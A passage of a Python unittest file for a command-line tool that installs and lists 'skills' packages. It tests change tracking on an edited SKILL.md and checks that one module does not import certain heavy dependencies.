        self.said('list', '--json')
        self.assertTrue(self.tureen('skills', 'list', '--place', gone)[2].endswith(said))

    def test_a_list_has_where_one_came_from_and_that_it_was_changed(self):
        self.do('add', self.zipped(*skill('sums')), '--yes')
        with open(os.path.join(self.library, 'sums', 'SKILL.md'), 'a', encoding='utf-8') as file:
            file.write('Mine.\n')
        self.assertEqual(self.cells()[0][3], 'changed · from skills.zip · changed since it was installed')

    def test_the_module_loads_nothing_of_the_window_s(self):
        from test_cli import NEVER
        made = subprocess.run([sys.executable, '-c', (
            'import json, sys; sys.path.insert(0, sys.argv[1])\n'
            'from src.cli import skill_imports as made\n'
            'from src.skills import packing, words\n'
            'print(json.dumps(sorted(sys.modules)))\n'
            'from src.skills import github_address\n'
            'print(json.dumps(sorted(sys.modules)))'), str(ROOT)], capture_output=True, text=True, timeout=60, check=True,
            env={**os.environ, 'PYTHONDONTWRITEBYTECODE': '1'})
        first, whole = (set(json.loads(line)) for line in made.stdout.splitlines())
        self.assertEqual([name for name in NEVER if name in first], [])
        # An address is read by the module the engine reads it with, which brings the tools' with it, as the approver does.
        self.assertEqual([name for name in NEVER if name in whole], ['jsonschema', 'referencing'])


if __name__ == '__main__':
    unittest.main()
